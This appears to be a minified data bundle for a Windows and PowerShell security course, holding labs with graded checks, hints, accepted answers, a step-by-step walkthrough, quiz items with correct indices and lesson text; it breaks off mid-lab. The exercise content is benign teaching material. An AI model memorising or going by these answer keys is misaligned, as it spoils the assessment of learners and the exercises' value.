import"./chunk.JYSITELL.js";var o={id:"04-windows-101",number:4,title:"Windows 101",tagline:"Look behind the desktop of the system that most companies run on.",skills:["PowerShell","Files and permissions","Processes and services","Registry","Accounts","Event logs","Autostart","Network and firewall","Defender"],summary:"Most office computers run Windows, so most attacks end there. You learn the system from the inside with PowerShell and the built-in tools, protect a laptop, and find out what happened on it.",qc:[20,18,17,14,9,9,5],rabbits:[{id:"solitaire",title:"The game that taught the mouse",story:"Solitaire came with Windows 3.0 in 1990. Many people had never used a mouse, and the cards taught them to click, drag and drop without a lesson. An intern wrote it. He was not paid for the game.",clue:"Try to start a card game that came with old versions of Windows.",when:"tried(/^(start |start-process |saps )?(sol|solitaire|freecell|spider)(\\.exe)?\\s*$/i)",link:["The history of the game","https://en.wikipedia.org/wiki/Microsoft_Solitaire"],clueHtml:"Try to start a card game that came with old versions of Windows."},{id:"con",title:"The folder nobody can make",story:"Since the early 1980s, CON, AUX, NUL and PRN have been names of devices: the keyboard and screen, the serial port, nothing at all, and the printer. Windows still refuses files with these names today, so that programs from that time keep working.",clue:"Try to make a folder called CON. It is not your fault.",when:"tried(/^(mkdir|md|new-item|ni)\\b.*\\b(con|aux|prn|nul|com1|lpt1)\\b/i)",link:["All the forbidden names","https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file"],clueHtml:"Try to make a folder called CON. It is not your fault."},{id:"clippy",title:"It looks like you are writing a command",story:"Clippy was a paper clip with eyes that lived in office programs from 1997. He offered help at the worst moments. People disliked him so much that his makers used his retirement to advertise the next version.",clue:"Call the most annoying paper clip in history.",when:"tried(/^(get-help |start |hey |help )?clippy/i)",link:["Who was he?","https://en.wikipedia.org/wiki/Office_Assistant"],clueHtml:"Call the most annoying paper clip in history."}],labs:[{schema_version:1,id:"01-first-steps",title:"First steps in PowerShell",summary:"Meet the command line of Windows, find commands you have never seen, and let the computer explain them.",track:"core",difficulty:"beginner",estimated_minutes:30,tags:["windows","powershell","help"],objectives:["Read the PowerShell prompt and its errors","Find and understand any command without the internet","Use aliases variables and the history","Tell which version of Windows a computer runs"],standards:{mitre_attack:["T1059.001","T1082"],nist:["NICE K0060"]},lesson:"lesson.md",desktop:{machine:"win",term:"powershell",apps:["powershell","files","guide"],open:["powershell"]},checks:[{id:"who",title:"Ask the computer who you are",detail:"The command is one word: `whoami`.",type:"simulated_state",condition:"ran(whoami)",see:{t:"Reading the prompt",id:"s-reading-the-prompt"},near:[{k:"cmd",re:"^who am i",fl:"i",html:"Almost. It is one word: <code>whoami</code>."},{k:"cmd",re:"^echo \\$?user",fl:"i",html:"In PowerShell that would be <code>$env:USERNAME</code>. The quick way is <code>whoami</code>."}],hints:["It is the same word as in Linux.","Type <code>whoami</code> and press Enter."],learnHtml:"A new computer, a new command line. The first question is always the same: as whom am I working? The answer has two parts, the computer and the user, with a backslash between them.",answer:{cmds:["whoami"]},titleHtml:"Ask the computer who you are",detailHtml:"The command is one word: <code>whoami</code>."},{id:"date",title:"Show the date and time with a real PowerShell command",detail:"It starts with `Get-`.",type:"simulated_state",condition:"ran(Get-Date)",see:{t:"Verb and noun",id:"s-verb-and-noun"},near:[{k:"cmd",re:"^date\\s*$",fl:"i",html:"That works as well, because PowerShell tries Get- in front of it. Get used to the full name: <code>Get-Date</code>."},{k:"cmd",re:"^get date",fl:"i",html:"There is a hyphen between the verb and the noun: <code>Get-Date</code>."}],hints:["You want to <em>get</em> the <em>date</em>.","Type <code>Get-Date</code>. Large and small letters do not matter."],learnHtml:"PowerShell commands consist of a verb and a noun: what to do, with what. <code>Get</code> only looks and never changes anything, so you can try every command that starts with it.",answer:{cmds:["Get-Date"]},titleHtml:"Show the date and time with a real PowerShell command",detailHtml:"It starts with <code>Get-</code>."},{id:"year",title:"Every result has parts. On which weekday was 1 January 2000?",type:"answer_submitted",prompt:"Weekday",accept:["saturday"],see:{t:"Everything is an object",id:"s-everything-is-an-object"},near:[{k:"ans",v:"wednesday",html:"That is today. Give Get-Date the other day: <code>(Get-Date 2000-01-01).DayOfWeek</code>."},{k:"ans",v:"sunday",html:"Not quite. Let the computer do it: <code>(Get-Date 2000-01-01).DayOfWeek</code>."},{k:"cmd",re:"^get-date 2000-01-01\\s*$",fl:"i",html:"The answer is already in that line. To get only the weekday: <code>(Get-Date 2000-01-01).DayOfWeek</code>."}],hints:["Give Get-Date the day: <code>Get-Date 2000-01-01</code>. The part with the weekday is called <code>DayOfWeek</code>.","Put the command in brackets, then a dot, then the name of the part.","<code>(Get-Date 2000-01-01).DayOfWeek</code> says <strong>Saturday</strong>."],learnHtml:"The result is not text, but an <strong>object</strong> with parts. You reach a part with a dot. Brackets say: do this first. So <code>(Get-Date).Year</code> gives only the year. Get-Date also accepts a day of your choice.",answer:{v:"saturday"},titleHtml:"Every result has parts. On which weekday was 1 January 2000?"},{id:"tab",title:"Type `Get-Comp` and let the Tab key finish the word. Then run it",type:"simulated_state",condition:"tab && ran(Get-ComputerInfo)",see:{t:"Find a command",id:"s-find-a-command"},near:[{k:"if",cond:"ran(Get-ComputerInfo) && !tab",html:"The command is right. Do it once more, and let Tab finish the word: <code>Get-Comp</code>, then the Tab key."},{k:"cmd",re:"^get-comp\\s*$",fl:"i",html:"Do not press Enter yet. Press Tab first, and the word completes itself."}],hints:["Type the first letters and press the Tab key, left of the Q.","Type <code>Get-Comp</code>, press Tab, and then Enter.","The full command is <code>Get-ComputerInfo</code>. Use Tab at least once."],learnHtml:"Nobody types long names. The <strong>Tab</strong> key completes commands, parameters, files and variables, and it prevents typing mistakes. If nothing happens, there are several choices. Press it a second time to see them.",answer:{steps:["The full command is <code>Get-ComputerInfo</code>.","Use Tab at least once."]},titleHtml:"Type <code>Get-Comp</code> and let the Tab key finish the word. Then run it"},{id:"ver",title:"Which build of Windows is this? Look for `OsBuildNumber`",type:"answer_submitted",prompt:"Build number",accept:["26100","10.0.26100"],see:{t:"Which Windows is this?",id:"s-which-windows-is-this"},near:[{k:"ans",v:"24h2",html:"That is the version. The task asks for the build number, five digits."},{k:"ans",v:"11",html:"That is the name for the shop window. The build has five digits."}],hints:["The list of <code>Get-ComputerInfo</code> is long, but sorted. Look for the line that begins with OsBuildNumber.","With brackets and a dot you get just this one: <code>(Get-ComputerInfo).OsBuildNumber</code>.","The build is <strong>26100</strong>. That is Windows 11, version 24H2."],learnHtml:"The <strong>build number</strong> says exactly which Windows this is. Security notices always name builds: &quot;affects build 26100 before 26100.2314&quot;. So it is the first thing to look up on a computer.",answer:{v:"26100"},titleHtml:"Which build of Windows is this? Look for <code>OsBuildNumber</code>"},{id:"find",title:"Which command shows the updates that are installed? Search for `*hotfix*`",type:"answer_submitted",prompt:"Command",accept:["get-hotfix"],see:{t:"Find a command",id:"s-find-a-command"},near:[{k:"cmd",re:"^get-command hotfix\\s*$",fl:"i",html:"Without stars, the name must match exactly. Write <code>*hotfix*</code>."},{k:"cmd",re:"^get-help .*hotfix",fl:"i",html:"That works, too. The name in the answer is what you need."}],hints:["<code>Get-Command</code> takes a pattern.","Type <code>Get-Command *hotfix*</code>.","There is one result: <strong>Get-HotFix</strong>. Run it if you like."],learnHtml:"There are more than a thousand commands, and nobody knows them all. <code>Get-Command</code> searches their names. A star stands for any text, so <code>*hotfix*</code> finds everything with &quot;hotfix&quot; in the middle.",answer:{v:"get-hotfix"},titleHtml:"Which command shows the updates that are installed? Search for <code>*hotfix*</code>"},{id:"help",title:"Read the examples in the help of `Get-Process`",type:"simulated_state",condition:"typed(/^(get-help|help|man)\\b(?=.*get-process)(?=.*-ex)/i)",see:{t:"Find a command",id:"s-find-a-command"},near:[{k:"cmd",re:"^(get-help|help|man) get-process\\s*$",fl:"i",html:"That is the short version. Add <code>-Examples</code> to see real lines."},{k:"cmd",re:"^get-process -?help|^get-process \\/\\?",fl:"i",html:"The other way round: <code>Get-Help Get-Process -Examples</code>."}],hints:["The command for help is <code>Get-Help</code>, followed by the name of the other command.","There is a parameter that shows only the examples. It is called <code>-Examples</code>.","Type <code>Get-Help Get-Process -Examples</code>."],learnHtml:"Every command brings its own manual. The examples are the best part: you see real lines that you can copy and change.",answer:{cmds:["Get-Help Get-Process -Examples"]},titleHtml:"Read the examples in the help of <code>Get-Process</code>"},{id:"alias",title:"`ls` works here, too. Which command is it really?",type:"answer_submitted",prompt:"Command",accept:["get-childitem","get-childitem."],see:{t:"Short names",id:"s-short-names"},near:[{k:"ans",v:"dir",html:"That is another alias for the same command. Ask <code>Get-Alias ls</code> for the real one."},{k:"ans",v:"ls",html:"And what stands behind it? Ask <code>Get-Alias ls</code>."}],hints:["<code>Get-Alias</code> lists all of them, or explains one.","Type <code>Get-Alias ls</code>. What is on the right of the arrow?","<code>ls</code> is <strong>Get-ChildItem</strong>. So are <code>dir</code> and <code>gci</code>."],learnHtml:"An <strong>alias</strong> is a second name for a command. PowerShell has some for people from Linux and from the old Command Prompt. Only the name is borrowed, not the options.",answer:{v:"get-childitem"},titleHtml:"<code>ls</code> works here, too. Which command is it really?"},{id:"error",title:"Make a mistake on purpose: run `Get-Prozess`. What kind of error does the last line name?",type:"answer_submitted",prompt:"FullyQualifiedErrorId",accept:["commandnotfoundexception","command not found","commandnotfound"],see:{t:"When it goes wrong",id:"s-when-it-goes-wrong"},near:[{k:"ans",v:"objectnotfound",html:"That is the category, one line higher. The task asks for the last line, FullyQualifiedErrorId."}],hints:["Type <code>Get-Prozess</code>, with a z. The command does not exist, and nothing can happen.","Look at the last line, after FullyQualifiedErrorId.","It is <strong>CommandNotFoundException</strong>: there is no command with this name."],learnHtml:"Red text looks angry, but it is a precise description. The first line says what is wrong, the line with <code>~~~</code> shows where, and the last one has a name that you can search for.",answer:{v:"commandnotfoundexception"},titleHtml:"Make a mistake on purpose: run <code>Get-Prozess</code>. What kind of error does the last line name?"},{id:"var",title:"Keep the name of this computer in a variable called `$pc`",type:"simulated_state",condition:"psvar(pc, WS-12)",see:{t:"Variables",id:"s-variables"},near:[{k:"cmd",re:`^\\$pc = ['"]?(?!ws-12)[a-z]`,fl:"i",html:"Look at the name of the computer first: <code>hostname</code>."},{k:"cmd",re:"^pc ?=",fl:"i",html:"A variable starts with a dollar sign: <code>$pc = $env:COMPUTERNAME</code>."},{k:"cmd",re:"^set ",fl:"i",html:"That is the way of the old Command Prompt. Here it is <code>$pc = $env:COMPUTERNAME</code>."},{k:"cmd",re:"^\\$pc = hostname",fl:"i",html:"Good idea, that works as well."}],hints:["The form is <code>$name = value</code>.","The value is already there, in <code>$env:COMPUTERNAME</code>.","Type <code>$pc = $env:COMPUTERNAME</code>. Then type <code>$pc</code> to look into it."],learnHtml:"A <strong>variable</strong> keeps something for later. <code>$env:COMPUTERNAME</code> is one that Windows fills in by itself. With <code>=</code> you give your own variable a value.",answer:{cmds:["$pc = $env:COMPUTERNAME"]},titleHtml:"Keep the name of this computer in a variable called <code>$pc</code>"},{id:"hist",title:"Show the commands you have typed so far",type:"simulated_state",condition:"ran(Get-History)",see:{t:"Find a command",id:"s-find-a-command"},near:[{k:"prog",name:"history"}],hints:["Verb and noun: you want to <em>get</em> the <em>history</em>.","Type <code>Get-History</code>. The short names are <code>h</code> and <code>history</code>."],learnHtml:"PowerShell remembers what you typed. The arrow keys go through the list, and one command shows all of it. On a real computer the lines are even kept in a file. After a break-in, this file is worth gold.",answer:{cmds:["Get-History"]},titleHtml:"Show the commands you have typed so far"},{id:"boot",title:"When did this computer start? How many full days ago was that?",detail:"Today is 18 November 2026.",type:"answer_submitted",prompt:"Days",accept:["2","two","2 days"],see:{t:"Which Windows is this?",id:"s-which-windows-is-this"},near:[{k:"ans",v:"3",html:"Count full days. <code>(Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime</code> does it for you."}],hints:["<code>Get-CimInstance Win32_OperatingSystem</code> gives an object. One of its parts is <code>LastBootUpTime</code>.","<code>(Get-CimInstance Win32_OperatingSystem).LastBootUpTime</code> shows the moment of the start. Compare it with today.","Let PowerShell calculate: <code>(Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime</code>. The first line says Days: <strong>2</strong>."],learnHtml:"How long has the computer been running? A machine that has not restarted for weeks has probably not finished installing its updates. <code>Get-CimInstance</code> asks Windows about itself. The class <strong>Win32_OperatingSystem</strong> knows the answer.",answer:{v:"2"},titleHtml:"When did this computer start? How many full days ago was that?",detailHtml:"Today is 18 November 2026."}],flags:[],quiz:[{id:"q1",prompt:"How are the names of PowerShell commands built?",options:["By chance","Noun, then verb","Two letters","Verb, a hyphen, noun"],correct:3,explanation:"Get-Process, Stop-Service, New-Item: what to do, then with what. The noun is always in the singular.",promptHtml:"How are the names of PowerShell commands built?",optionsHtml:["By chance","Noun, then verb","Two letters","Verb, a hyphen, noun"],explHtml:"Get-Process, Stop-Service, New-Item: what to do, then with what. The noun is always in the singular."},{id:"q2",prompt:"You forgot the name of a command that deals with services. What do you type?",options:["`Get-Service help`","`Get-Command *service*`","`find service`","`Get-History`"],correct:1,explanation:"`Get-Command` searches the names of all commands. The stars stand for any text before and after.",promptHtml:"You forgot the name of a command that deals with services. What do you type?",optionsHtml:["<code>Get-Service help</code>","<code>Get-Command *service*</code>","<code>find service</code>","<code>Get-History</code>"],explHtml:"<code>Get-Command</code> searches the names of all commands. The stars stand for any text before and after."},{id:"q3",prompt:"What does `ls` do in PowerShell?",options:["Nothing, it is a Linux command","It shows the services","It starts a Linux program","It is a short name for `Get-ChildItem`"],correct:3,explanation:"It is an alias. The options are the ones of Get-ChildItem, so `ls -la` does not work.",promptHtml:"What does <code>ls</code> do in PowerShell?",optionsHtml:["Nothing, it is a Linux command","It shows the services","It starts a Linux program","It is a short name for <code>Get-ChildItem</code>"],explHtml:"It is an alias. The options are the ones of Get-ChildItem, so <code>ls -la</code> does not work."},{id:"q4",prompt:"What is different about the output of PowerShell commands?",options:["It cannot be saved","It is always in colour","It consists of objects with properties, not of plain text","It is encrypted"],correct:2,explanation:"That is why you can write `(Get-Date).Year` and need no text tools to cut out the year.",promptHtml:"What is different about the output of PowerShell commands?",optionsHtml:["It cannot be saved","It is always in colour","It consists of objects with properties, not of plain text","It is encrypted"],explHtml:"That is why you can write <code>(Get-Date).Year</code> and need no text tools to cut out the year."},{id:"q5",prompt:"You see red text after a command. What is the best thing to do?",options:["Restart the computer","Type the same line again","Close the window","Read the first line: it says what is wrong and where"],correct:3,explanation:"The first line names the problem in plain words. The last line holds a name that you can search for.",promptHtml:"You see red text after a command. What is the best thing to do?",optionsHtml:["Restart the computer","Type the same line again","Close the window","Read the first line: it says what is wrong and where"],explHtml:"The first line names the problem in plain words. The last line holds a name that you can search for."}],groups:[{title:"Say hello",checks:["who","date","year","tab"]},{title:"Find your way alone",checks:["ver","find","help","alias"]},{title:"Stay calm",checks:["error","var","hist","boot"]}],walk:`<ol>
<li><code>whoami</code></li>
<li><code>Get-Date</code></li>
<li><code>(Get-Date 2000-01-01).DayOfWeek</code>: Saturday</li>
<li><code>Get-Comp</code>, Tab, Enter</li>
<li><code>(Get-ComputerInfo).OsBuildNumber</code>: 26100</li>
<li><code>Get-Command *hotfix*</code>: Get-HotFix</li>
<li><code>Get-Help Get-Process -Examples</code></li>
<li><code>Get-Alias ls</code>: Get-ChildItem</li>
<li><code>Get-Prozess</code>: CommandNotFoundException</li>
<li><code>$pc = $env:COMPUTERNAME</code></li>
<li><code>Get-History</code></li>
<li><code>(Get-CimInstance Win32_OperatingSystem).LastBootUpTime</code>: two days ago</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What PowerShell is, and how it differs from the Linux shell</li>
<li>How to find a command when you only know what you want</li>
<li>How to read help pages and errors</li>
<li>How to see which Windows a computer runs</li>
</ul>
<h2 id="s-three-command-lines">Three command lines</h2>
<p>Windows has collected several command lines over the years.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Window</th>
<th>Since</th>
<th>Good for</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Command Prompt</strong> (<code>cmd</code>)</td>
<td>The 1980s, as part of MS-DOS</td>
<td>Old scripts, quick checks</td>
</tr>
<tr>
<td><strong>Windows PowerShell</strong> 5.1</td>
<td>2006, part of every Windows</td>
<td>Managing Windows</td>
</tr>
<tr>
<td><strong>PowerShell</strong> 7</td>
<td>2016, also for Linux and macOS</td>
<td>The newest features, must be installed</td>
</tr>
</tbody></table></div>
<p>This module uses Windows PowerShell 5.1, because it is on every Windows computer you will meet. Administrators love it, and so do attackers: it is powerful, and it is already there.</p>
<h2 id="s-reading-the-prompt">Reading the prompt</h2>
<pre><code>PS C:\\Users\\mary&gt;
</code></pre>
<p><code>PS</code> means PowerShell. Then comes the folder you are in. Windows gives every drive a letter, and writes paths with a backslash: <code>C:\\Users\\mary</code>. Large and small letters are the same in names and commands.</p>
<h2 id="s-verb-and-noun">Verb and noun</h2>
<p>Most commands have the form <strong>Verb-Noun</strong>. Such a command is called a <strong>cmdlet</strong> (say &quot;command-let&quot;).</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Verb</th>
<th>Does</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get</code></td>
<td>Shows, changes nothing</td>
<td><code>Get-Process</code></td>
</tr>
<tr>
<td><code>Set</code></td>
<td>Changes</td>
<td><code>Set-Service</code></td>
</tr>
<tr>
<td><code>New</code>, <code>Remove</code></td>
<td>Creates, deletes</td>
<td><code>New-Item</code>, <code>Remove-Item</code></td>
</tr>
<tr>
<td><code>Start</code>, <code>Stop</code>, <code>Restart</code></td>
<td>As the name says</td>
<td><code>Restart-Service</code></td>
</tr>
<tr>
<td><code>Enable</code>, <code>Disable</code></td>
<td>Switches on and off</td>
<td><code>Disable-LocalUser</code></td>
</tr>
<tr>
<td><code>Test</code></td>
<td>Checks, answers yes or no</td>
<td><code>Test-Path</code></td>
</tr>
</tbody></table></div>
<p>Commands that start with <code>Get</code> are safe to try. They only look.</p>
<h2 id="s-find-a-command">Find a command</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>You type</th>
<th>You get</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-Command *user*</code></td>
<td>Every command with &quot;user&quot; in its name</td>
</tr>
<tr>
<td><code>Get-Command -Verb Get</code></td>
<td>Everything that only looks</td>
</tr>
<tr>
<td><code>Get-Help Get-Process</code></td>
<td>What it does and how to write it</td>
</tr>
<tr>
<td><code>Get-Help Get-Process -Examples</code></td>
<td>Only the examples. Start here</td>
</tr>
<tr>
<td><code>Get-Help Get-Process -Full</code></td>
<td>Everything, with every parameter</td>
</tr>
</tbody></table></div>
<p><strong>Tab</strong> completes names, parameters and paths. Type <code>Get-Comp</code>, press Tab, done. If there are several choices, press it again.</p>
<h2 id="s-everything-is-an-object">Everything is an object</h2>
<p>In Linux, commands print text. In PowerShell they give back <strong>objects</strong>: things with named parts. The parts are called <strong>properties</strong>. You reach them with a dot.</p>
<pre><code>Get-Date                    the date as you know it
(Get-Date).Year             only the year
(Get-Date).DayOfWeek        only the weekday
(Get-Date 1969-07-20).DayOfWeek
</code></pre>
<p>The brackets mean: do this first, then take the part. You will use this all the time.</p>
<h2 id="s-short-names">Short names</h2>
<p>Some commands have an <strong>alias</strong>, a second name. People who come from Linux or from the old Command Prompt feel at home.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Alias</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td><code>ls</code>, <code>dir</code>, <code>gci</code></td>
<td><code>Get-ChildItem</code></td>
</tr>
<tr>
<td><code>cd</code>, <code>sl</code></td>
<td><code>Set-Location</code></td>
</tr>
<tr>
<td><code>cat</code>, <code>type</code>, <code>gc</code></td>
<td><code>Get-Content</code></td>
</tr>
<tr>
<td><code>cp</code>, <code>mv</code>, <code>rm</code></td>
<td><code>Copy-Item</code>, <code>Move-Item</code>, <code>Remove-Item</code></td>
</tr>
<tr>
<td><code>ps</code>, <code>kill</code></td>
<td><code>Get-Process</code>, <code>Stop-Process</code></td>
</tr>
<tr>
<td><code>cls</code>, <code>clear</code></td>
<td><code>Clear-Host</code></td>
</tr>
</tbody></table></div>
<p>Only the name is the same. The options are those of the PowerShell command: <code>ls -Recurse</code> works, <code>ls -la</code> does not. In scripts, write the full name.</p>
<h2 id="s-variables">Variables</h2>
<p>A <strong>variable</strong> keeps a result for later. Its name starts with a dollar sign.</p>
<pre><code>$name = &quot;Mary&quot;
$pc = $env:COMPUTERNAME
&quot;Hello $name, this is $pc&quot;
</code></pre>
<p>Variables that start with <code>$env:</code> belong to the system: <code>$env:USERNAME</code>, <code>$env:COMPUTERNAME</code>, <code>$env:Path</code>.</p>
<h2 id="s-when-it-goes-wrong">When it goes wrong</h2>
<pre><code>Get-Prozess : The term &#39;Get-Prozess&#39; is not recognized as the name of a cmdlet...
At line:1 char:1
+ Get-Prozess
+ ~~~~~~~~~~~
    + CategoryInfo          : ObjectNotFound: (Get-Prozess:String) [], CommandNotFoundException
    + FullyQualifiedErrorId : CommandNotFoundException
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Line</th>
<th>Tells you</th>
</tr>
</thead>
<tbody><tr>
<td>First</td>
<td>What is wrong, in plain words</td>
</tr>
<tr>
<td><code>At line:1 char:1</code></td>
<td>Where. Important in scripts</td>
</tr>
<tr>
<td>The one with <code>~~~</code></td>
<td>The exact part of your line</td>
</tr>
<tr>
<td><code>FullyQualifiedErrorId</code></td>
<td>A name you can search for</td>
</tr>
</tbody></table></div>
<p><code>$Error[0]</code> shows the last error once more.</p>
<h2 id="s-which-windows-is-this">Which Windows is this?</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-ComputerInfo</code></td>
<td>A long list: version, build, model, memory</td>
</tr>
<tr>
<td><code>systeminfo</code></td>
<td>The classic program for the same job</td>
</tr>
<tr>
<td><code>(Get-CimInstance Win32_OperatingSystem).LastBootUpTime</code></td>
<td>Since when it has been running</td>
</tr>
<tr>
<td><code>Get-HotFix</code></td>
<td>Installed updates</td>
</tr>
<tr>
<td><code>winver</code></td>
<td>A small window with the version</td>
</tr>
</tbody></table></div>
<p>The <strong>build number</strong> matters most in security, because updates and weaknesses are listed by build. Windows 11 version 24H2 has the build 26100. Get-ComputerInfo and other old places may still say &quot;Windows 10&quot; in some fields. Trust the build number.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/powershell/" target="_blank" rel="noopener noreferrer">PowerShell documentation</a></li>
<li><a href="https://learn.microsoft.com/en-us/powershell/scripting/developer/cmdlet/approved-verbs-for-windows-powershell-commands" target="_blank" rel="noopener noreferrer">Approved verbs for PowerShell commands</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"monad",title:"It was almost called Monad",story:"In 2002, Jeffrey Snover described a new shell in a paper called the Monad Manifesto. Text was the wrong idea for Windows, he said, objects were better. He was moved to a lower job for it at first. Four years later it shipped as PowerShell.",clue:"PowerShell had another name while it was being built. Five letters, from philosophy. Say it.",when:"tried(/monad/i)",link:["The Monad Manifesto","https://www.jsnover.com/Docs/MonadManifesto.pdf"],clueHtml:"PowerShell had another name while it was being built. Five letters, from philosophy. Say it."},{id:"midnight95",title:"People queued for this",story:"On 24 August 1995, shops opened at midnight and people queued around the block. Not for a phone, but for an operating system in a box: Windows 95, with the first Start button. A song by the Rolling Stones played in the advert.",clue:"Ask PowerShell about the day when Windows 95 went on sale. August 1995 is a good start.",when:"tried(/1995-0?8-24|24[ .-]?(aug|0?8)\\w*[ .-]?1995|(aug\\w*|0?8)[ \\/]24,?[ \\/]1995/i)",link:["Windows 95","https://en.wikipedia.org/wiki/Windows_95"],clueHtml:"Ask PowerShell about the day when Windows 95 went on sale. August 1995 is a good start."},{id:"win9",title:"What happened to Windows 9?",story:"After 8 came 10. A popular explanation: many old programs checked if the name began with Windows 9, and meant 95 and 98. A Windows 9 would have confused them. The company only said that the new version was a big step.",clue:"Look for a version of Windows that never existed.",when:"tried(/windows ?9\\b/i)",link:["Windows 10, on the name","https://en.wikipedia.org/wiki/Windows_10#Naming"],clueHtml:"Look for a version of Windows that never existed."}]},{schema_version:1,id:"02-files",title:"Files, folders and what they hide",summary:"Move, copy, search and delete with PowerShell, then find out where a download came from and whether it is genuine.",track:"core",difficulty:"beginner",estimated_minutes:40,tags:["windows","powershell","files","hashes","signatures"],objectives:["Work with files and folders in PowerShell","See hidden files and hidden streams","Check a download with a hash and a signature","Search text in many files"],standards:{mitre_attack:["T1564.001","T1564.004","T1553.005","T1204.002"],cwe:["CWE-494"]},lesson:"lesson.md",desktop:{machine:"win",term:"powershell",apps:["powershell","files","editor","guide"],open:["powershell"],files:[{path:"C:\\Users\\mary\\Documents\\door-codes.txt",attr:"HA",content:`Back door of the office: ask Paige, not me
I changed them again
`,age:31},{path:"C:\\Users\\mary\\Documents\\old-rota.txt",content:`Rota of 2025
Mary: Monday to Thursday
Lily: Friday
`,age:300},{path:"C:\\Users\\mary\\Documents\\costs-berth4.csv",content:`Item,Euro
Fenders,1800
Paint,240
Rope,615
`,age:8},{path:"C:\\Users\\mary\\Documents\\~draft1.tmp",content:"tmp",age:2},{path:"C:\\Users\\mary\\Documents\\~draft2.tmp",content:"tmp",age:2},{path:"C:\\Users\\mary\\Documents\\~draft3.tmp",content:"tmp",age:1},{path:"C:\\Users\\mary\\Documents\\arrivals.log",content:`2026-11-16 06:10 MV Solveig      berth 2
2026-11-16 13:45 MV Aurelia      berth 1
2026-11-17 05:30 MV Northwind    berth 3
2026-11-17 19:20 MV Corvina      berth 2
2026-11-18 04:55 MV Halcyon      berth 1
`,age:0},{path:"C:\\Users\\mary\\Downloads\\tidetable-setup.exe",exe:41,zone:"https://tidetables.example/download/tidetable-setup.exe",pub:"Tide Software",age:1},{path:"C:\\Users\\mary\\Downloads\\tidetable-setup-fast.exe",exe:57,zone:"https://free-soft-mirror.example/get.php?id=881",age:1},{path:"C:\\Users\\mary\\Downloads\\checksums.txt",content:`Tide Software, official SHA256 checksums

347C0BAD172D9A6A0521F9960835CBC34A82E33587D5FFE91101C6849D9ED5B8  tidetable-setup.exe
`,age:1,zone:"https://tidetables.example/checksums.txt"}]},checks:[{id:"go",title:"Go to the folder Documents",type:"simulated_state",condition:"at(/C/Users/mary/Documents)",see:{t:"Everyday commands",id:"s-everyday-commands"},near:[{k:"cmd",re:"^cd \\/|^cd ~\\/",fl:"i",html:"PowerShell understands both kinds of slashes, but this folder is right here: <code>cd Documents</code>."}],hints:["The command is the same as in Linux.","Type <code>cd Documents</code>. The prompt shows where you are."],learnHtml:"You start in the folder of the user, <code>C:\\Users\\mary</code>. Windows writes paths with a backslash. <code>cd</code> works as everywhere, and Tab completes the names of folders.",answer:{cmds:["cd Documents"]},titleHtml:"Go to the folder Documents"},{id:"hid",title:"There is a hidden file in this folder. What is it called?",type:"answer_submitted",prompt:"File name",accept:["door-codes.txt","door-codes"],see:{t:"Hidden files",id:"s-hidden-files"},near:[{k:"cmd",re:"^(ls|dir|gci) -(la|a|al)\\b",fl:"i",html:"That is Linux. Here it is <code>ls -Force</code>."},{k:"cmd",re:"^dir \\/a",fl:"i",html:"That is for the old Command Prompt. In PowerShell: <code>dir -Force</code>."},{k:"ans",v:"desktop.ini",html:"Not in this folder. Try <code>Get-ChildItem -Hidden</code>."}],hints:["<code>Get-ChildItem</code> has a parameter that forces it to show everything.","<code>Get-ChildItem -Force</code> shows all, <code>Get-ChildItem -Hidden</code> only the hidden ones. Look for an <code>h</code> in the first column.","The file is called <strong>door-codes.txt</strong>. Hiding is not protecting: everybody can read it."],learnHtml:"Windows does not start hidden names with a dot, as Linux does. A file is hidden when it has the attribute Hidden. The list leaves it out until you ask for it.",answer:{v:"door-codes.txt"},titleHtml:"There is a hidden file in this folder. What is it called?"},{id:"mk",title:"Make a folder called `Berth4` in Documents",type:"simulated_state",condition:"isdir(/C/Users/mary/Documents/Berth4)",see:{t:"Everyday commands",id:"s-everyday-commands"},near:[{k:"cmd",re:"^(new-item|ni) berth4\\s*$",fl:"i",html:"That makes a file. For a folder: <code>New-Item Berth4 -ItemType Directory</code>. Delete the file first with <code>rm Berth4</code>."}],hints:["<code>New-Item</code> with <code>-ItemType Directory</code>, or the short name you know from Linux.","Type <code>mkdir Berth4</code>, inside Documents."],learnHtml:"A folder is an item like a file. <code>New-Item</code> makes both, and <code>-ItemType</code> says which. For folders there is a short way.",answer:{cmds:["mkdir Berth4"]},titleHtml:"Make a folder called <code>Berth4</code> in Documents"},{id:"cp",title:"Copy both CSV files into it, with one command",type:"simulated_state",condition:"wexists(C:\\Users\\mary\\Documents\\Berth4\\costs-berth4.csv) && wexists(C:\\Users\\mary\\Documents\\Berth4\\budget-2026.csv) && wexists(C:\\Users\\mary\\Documents\\budget-2026.csv)",see:{t:"Everyday commands",id:"s-everyday-commands"},near:[{k:"cmd",re:"^(move-item|mv|mi)\\b.*csv",fl:"i",html:"That moves them away. The originals must stay: use <code>Copy-Item</code>."},{k:"cmd",re:"^(copy-item|cp|copy) \\S+\\.csv berth4",fl:"i",html:"One is there. <code>*.csv</code> takes both at once."}],hints:["<code>Copy-Item</code> needs two things: what, and where to.","Type <code>Copy-Item *.csv Berth4</code>."],learnHtml:"A star stands for any text. <code>*.csv</code> means every file that ends with .csv. So one command is enough for a hundred files.",answer:{cmds:["Copy-Item *.csv Berth4"]},titleHtml:"Copy both CSV files into it, with one command"},{id:"ren",title:"`old-rota.txt` has a bad name. Call it `rota-2025.txt`",type:"simulated_state",condition:"wexists(C:\\Users\\mary\\Documents\\rota-2025.txt) && wgone(C:\\Users\\mary\\Documents\\old-rota.txt)",see:{t:"Everyday 